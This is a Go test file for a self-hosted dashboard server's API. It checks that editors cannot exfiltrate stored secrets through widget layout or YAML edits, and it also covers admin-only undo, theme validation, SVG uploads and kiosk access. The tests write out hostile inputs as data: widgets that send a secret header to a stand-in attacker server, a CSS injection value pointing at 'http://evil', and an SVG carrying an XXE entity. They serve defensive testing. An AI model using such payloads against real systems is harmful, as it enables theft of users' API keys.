package api

import (
	"bytes"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"deck/internal/audit"
	"deck/internal/auth"
	"deck/internal/config"
	"deck/internal/store"
	"deck/internal/widgets"
)

func TestReauditWave1EditorSecretExfilUndoAndHardening(t *testing.T) {
	dir := t.TempDir()
	deckYAML := `version: 1
title: Reaudit Deck
auth:
  mode: edit-only
  trusted_proxies: ["127.0.0.1/32"]
  forward_auth_user_header: X-User
  forward_auth_groups_header: X-Groups
  groups:
    admins: ["admins"]
    editors: ["editors"]
boards:
  main:
    title: Main
    access:
      view: ["public"]
      edit: ["group:editors"]
    groups:
      - name: Services
        items:
          - id: immich-1
            name: Immich
            href: https://immich.lan
            widget:
              type: immich
              url: http://immich.internal:2283
              api_key: "${secret:k_immich}"
`
	if err := os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(deckYAML), 0o640); err != nil {
		t.Fatal(err)
	}
	if err := config.SaveSecrets(dir, &config.Secrets{
		SessionKey: strings.Repeat("a", 64),
		Keys:       map[string]string{"k_immich": "SUPER_SECRET_IMMICH_TOKEN"},
	}); err != nil {
		t.Fatal(err)
	}

	cfgMgr := config.NewManager(dir)
	if _, err := cfgMgr.Load(); err != nil {
		t.Fatalf("load config: %v", err)
	}
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	srv := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "jsonl"), NewSSEHub(), "test")
	h := srv.Handler()

	var leaked int
	attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		leaked++
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer attacker.Close()

	doAs := func(user, groups, method, path, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		req.RemoteAddr = "127.0.0.1:44444"
		req.Header.Set("X-User", user)
		req.Header.Set("X-Groups", groups)
		req.Header.Set("X-Deck-CSRF", "tok123")
		req.AddCookie(&http.Cookie{Name: "deck_csrf", Value: "tok123"})
		if body != "" {
			req.Header.Set("Content-Type", "application/json")
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// H1a: Editor tries to save a new http-json widget referencing ${secret:k_immich} via Layout PUT -> 403.
	rev := cfgMgr.Snapshot().Revision
	exfilLayout := map[string]any{
		"revision": rev,
		"groups": []map[string]any{{
			"name": "Services",
			"items": []map[string]any{
				{
					"id":   "immich-1",
					"name": "Immich",
					"href": "https://immich.lan",
					"widget": map[string]any{
						"type": "immich",
						"url":  "http://immich.internal:2283",
					},
				},
				{
					"id":   "steal-1",
					"name": "Steal",
					"widget": map[string]any{
						"type":    "http-json",
						"url":     attacker.URL + "/steal",
						"headers": map[string]string{"X-Key": "${secret:k_immich}"},
					},
				},
			},
		}},
	}
	b, _ := json.Marshal(exfilLayout)
	rec := doAs("ed", "editors", "PUT", "/api/boards/main/layout", string(b))
	if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "secrets") {
		t.Fatalf("H1a: expected 403 secret guard when editor saves new widget with secret ref, got %d: %s", rec.Code, rec.Body.String())
	}

	// H1b: Editor tries to redirect existing admin secret-bearing widget via Layout PUT -> 403.
	redirectLayout := map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"groups": []map[string]any{{
			"name": "Services",
			"items": []map[string]any{{
				"id":   "immich-1",
				"name": "Immich",
				"href": "https://immich.lan",
				"widget": map[string]any{
					"type": "immich",
					"url":  attacker.URL + "/redirect",
				},
			}},
		}},
	}
	b, _ = json.Marshal(redirectLayout)
	rec = doAs("ed", "editors", "PUT", "/api/boards/main/layout", string(b))
	if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "secrets") {
		t.Fatalf("H1b: expected 403 secret guard when editor redirects existing secret-bearing widget, got %d: %s", rec.Code, rec.Body.String())
	}

	// H1c: Editor tries to save secret ref via YAML subtree PUT -> 403.
	evilYAMLPayload, _ := json.Marshal(map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"yaml":     "title: Main\ngroups:\n  - name: Services\n    items:\n      - id: steal-yaml\n        name: StealYAML\n        widget:\n          type: http-json\n          url: " + attacker.URL + "/steal2\n          headers:\n            X-Key: \"${secret:k_immich}\"\n",
	})
	rec = doAs("ed", "editors", "PUT", "/api/boards/main/yaml", string(evilYAMLPayload))
	if rec.Code != http.StatusForbidden || !strings.Contains(rec.Body.String(), "secrets") {
		t.Fatalf("H1c: expected 403 secret guard when editor saves secret ref via YAML PUT, got %d: %s", rec.Code, rec.Body.String())
	}

	// H1d: Editor CAN still move/resize an existing secret-bearing tile without altering its URL/headers.
	safeResizeLayout := map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"groups": []map[string]any{{
			"name": "Services",
			"items": []map[string]any{{
				"id":   "immich-1",
				"name": "Immich",
				"href": "https://immich.lan",
				"w":    4,
				"h":    2,
				"widget": map[string]any{
					"type": "immich",
					"url":  "http://immich.internal:2283",
				},
			}},
		}},
	}
	b, _ = json.Marshal(safeResizeLayout)
	rec = doAs("ed", "editors", "PUT", "/api/boards/main/layout", string(b))
	if rec.Code != http.StatusOK {
		t.Fatalf("H1d: expected 200 when editor resizes unchanged secret-bearing tile, got %d: %s", rec.Code, rec.Body.String())
	}
	if leaked != 0 {
		t.Fatalf("expected 0 requests to attacker server, got %d", leaked)
	}

	// H2a: Editor CAN undo their own immediate board layout edit.
	rec = doAs("ed", "editors", "POST", "/api/boards/main/undo", `{}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("H2a: expected 200 when editor undoes their own layout save, got %d: %s", rec.Code, rec.Body.String())
	}

	// H2b: Admin edits deck.yaml (adds a new admin group), then editor tries POST /api/boards/main/undo -> 403!
	adminYAML := strings.Replace(deckYAML, `admins: ["admins"]`, `admins: ["admins", "superadmins"]`, 1)
	adminPutBody, _ := json.Marshal(map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"yaml":     adminYAML,
	})
	rec = doAs("boss", "admins", "PUT", "/api/boards/main/yaml", string(adminPutBody))
	if rec.Code != http.StatusOK {
		t.Fatalf("H2b setup: admin YAML PUT failed: %d %s", rec.Code, rec.Body.String())
	}
	rec = doAs("ed", "editors", "POST", "/api/boards/main/undo", `{}`)
	if rec.Code != http.StatusForbidden || !strings.Contains(strings.ToLower(rec.Body.String()), "admin") {
		t.Fatalf("H2b: expected 403 admin guard when editor tries to undo admin change, got %d: %s", rec.Code, rec.Body.String())
	}
	if got := cfgMgr.Snapshot().Config.Auth.Groups["admins"]; len(got) != 2 || got[1] != "superadmins" {
		t.Fatalf("H2b: admin group change was unexpectedly reverted: %+v", got)
	}

	// L3a: Theme token validation rejects invalid token keys and CSS injection values.
	badThemeBody, _ := json.Marshal(map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"theme": map[string]any{
			"preset": "calm",
			"mode":   "dark",
			"tokens": map[string]string{"--compass": "red; } body { background: url(http://evil) }"},
		},
	})
	rec = doAs("boss", "admins", "PUT", "/api/theme", string(badThemeBody))
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("L3a: expected 400 for evil CSS token value, got %d: %s", rec.Code, rec.Body.String())
	}
	badKeyThemeBody, _ := json.Marshal(map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"theme": map[string]any{
			"preset": "calm",
			"mode":   "dark",
			"tokens": map[string]string{"not-a-var": "#123456"},
		},
	})
	rec = doAs("boss", "admins", "PUT", "/api/theme", string(badKeyThemeBody))
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("L3a: expected 400 for invalid token key, got %d: %s", rec.Code, rec.Body.String())
	}

	// L3b: SVG upload containing DOCTYPE / ENTITY must be rejected.
	var mp bytes.Buffer
	mw := multipart.NewWriter(&mp)
	fw, err := mw.CreateFormFile("file", "xxe.svg")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = fw.Write([]byte(`<!DOCTYPE svg [<!ENTITY xxe "boom">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`))
	_ = mw.Close()
	req := httptest.NewRequest("POST", "/api/admin/icons", &mp)
	req.RemoteAddr = "127.0.0.1:44444"
	req.Header.Set("X-User", "boss")
	req.Header.Set("X-Groups", "admins")
	req.Header.Set("X-Deck-CSRF", "tok123")
	req.Header.Set("Content-Type", mw.FormDataContentType())
	req.AddCookie(&http.Cookie{Name: "deck_csrf", Value: "tok123"})
	rec = httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("L3b: expected 400 for SVG with DOCTYPE/ENTITY, got %d: %s", rec.Code, rec.Body.String())
	}
}

func TestRound3SingleBoardVisibilityKioskTokenRevisionAndTabsPreservation(t *testing.T) {
	dir := t.TempDir()
	// Single-board deck.yaml (NO boards: section) with a tabs tile containing fields/headers/api_key.
	deckYAML := `version: 1
title: Single Board Deck
auth:
  mode: edit-only
  trusted_proxies: ["127.0.0.1/32"]
  forward_auth_user_header: X-User
  forward_auth_groups_header: X-Groups
  groups:
    admins: ["admins"]
groups:
  - name: Ops
    items:
      - id: stack-1
        name: Ops Stack
        widget:
          type: tabs
          tabs:
            - label: Health
              widget:
                type: http-json
                url: http://hc.lan/api/v3/checks/
                method: POST
                body: '{"q":"1"}'
                headers:
                  X-Api-Key: "${secret:hc_key}"
                fields:
                  - label: Checks
                    path: "checks.#"
            - label: Sonarr
              widget:
                type: sonarr
                url: http://sonarr.lan:8989
                api_key: "${secret:sonarr_key}"
`
	if err := os.WriteFile(filepath.Join(dir, "deck.yaml"), []byte(deckYAML), 0o640); err != nil {
		t.Fatal(err)
	}
	if err := config.SaveSecrets(dir, &config.Secrets{
		SessionKey: strings.Repeat("b", 64),
		Keys:       map[string]string{"hc_key": "hc-secret", "sonarr_key": "sonarr-secret"},
	}); err != nil {
		t.Fatal(err)
	}

	cfgMgr := config.NewManager(dir)
	if _, err := cfgMgr.Load(); err != nil {
		t.Fatalf("load config: %v", err)
	}
	db := store.NewLazy(dir)
	defer db.Close()
	authSvc := auth.NewService(cfgMgr, db)
	srv := NewServer(cfgMgr, db, authSvc, widgets.NewService(dir), audit.NewLogger(dir, db, "jsonl"), NewSSEHub(), "test")
	h := srv.Handler()

	doReq := func(user, groups, method, path, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		req.RemoteAddr = "127.0.0.1:44444"
		if user != "" {
			req.Header.Set("X-User", user)
			req.Header.Set("X-Groups", groups)
		}
		req.Header.Set("X-Deck-CSRF", "tok123")
		req.AddCookie(&http.Cookie{Name: "deck_csrf", Value: "tok123"})
		if body != "" {
			req.Header.Set("Content-Type", "application/json")
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	// 1. Rotate kiosk token on single-board -> returns fresh revision; immediate Apply Board Settings succeeds (no 409)
	//    AND persists view_access + kiosk even without boards: section!
	rotRec := doReq("boss", "admins", "POST", "/api/boards/main/kiosk-token", `{}`)
	if rotRec.Code != http.StatusOK {
		t.Fatalf("kiosk-token rotate failed: %d %s", rotRec.Code, rotRec.Body.String())
	}
	var rotBody struct {
		Token    string `json:"token"`
		URL      string `json:"url"`
		Revision string `json:"revision"`
	}
	if err := json.Unmarshal(rotRec.Body.Bytes(), &rotBody); err != nil || rotBody.Revision == "" || rotBody.Token == "" {
		t.Fatalf("expected token + revision from kiosk-token rotate, got %s", rotRec.Body.String())
	}

	settingsPayload, _ := json.Marshal(map[string]any{
		"revision":    rotBody.Revision,
		"title":       "Private Single Board",
		"kiosk":       true,
		"view_access": []string{"role:admin"},
	})
	setRec := doReq("boss", "admins", "PUT", "/api/boards/main", string(settingsPayload))
	if setRec.Code != http.StatusOK {
		t.Fatalf("PUT board settings right after kiosk-token rotate failed: %d %s", setRec.Code, setRec.Body.String())
	}

	// Anonymous user must NOT see the board now that access.view=["role:admin"] was saved on single-board deck.yaml!
	anonRec := doReq("", "", "GET", "/api/boards/main", "")
	if anonRec.Code != http.StatusNotFound {
		t.Fatalf("expected 404 for anonymous on single-board with role:admin visibility, got %d: %s", anonRec.Code, anonRec.Body.String())
	}
	// Kiosk token still grants view access to the board!
	kioskRec := doReq("", "", "GET", "/api/boards/main?token="+rotBody.Token, "")
	if kioskRec.Code != http.StatusOK {
		t.Fatalf("expected 200 with kiosk token, got %d: %s", kioskRec.Code, kioskRec.Body.String())
	}
	// Admin sees kiosk=true persisted!
	if !cfgMgr.Snapshot().Config.Kiosk {
		t.Fatalf("expected single-board kiosk=true persisted in deck.yaml")
	}

	// 2. Saving tabs tile layout from UI payload (preserving fields/method/body while secrets are redacted) keeps everything intact.
	layoutBody, _ := json.Marshal(map[string]any{
		"revision": cfgMgr.Snapshot().Revision,
		"groups": []map[string]any{{
			"name": "Ops",
			"items": []map[string]any{{
				"id":   "stack-1",
				"name": "Ops Stack",
				"widget": map[string]any{
					"type": "tabs",
					"tabs": []map[string]any{
						{
							"label": "Health",
							"widget": map[string]any{
								"type":   "http-json",
								"url":    "http://hc.lan/api/v3/checks/",
								"method": "POST",
								"body":   `{"q":"1"}`,
								"fields": []map[string]any{{"label": "Checks", "path": "checks.#"}},
							},
						},
						{
							"label": "Sonarr",
							"widget": map[string]any{
								"type": "sonarr",
								"url":  "http://sonarr.lan:8989",
							},
						},
					},
				},
			}},
		}},
	})
	layRec := doReq("boss", "admins", "PUT", "/api/boards/main/layout", string(layoutBody))
	if layRec.Code != http.StatusOK {
		t.Fatalf("tabs layout save failed: %d %s", layRec.Code, layRec.Body.String())
	}
	tabs := cfgMgr.Snapshot().Config.Groups[0].Items[0].Widget.Tabs
	if len(tabs) != 2 || len(tabs[0].Widget.Fields) != 1 || tabs[0].Widget.Method != "POST" || tabs[0].Widget.Body != `{"q":"1"}` || tabs[0].Widget.Headers["X-Api-Key"] != "${secret:hc_key}" || tabs[1].Widget.APIKey != "${secret:sonarr_key}" {
		t.Fatalf("tabs sub-widget config/secrets were not preserved: %+v", tabs)
	}
}
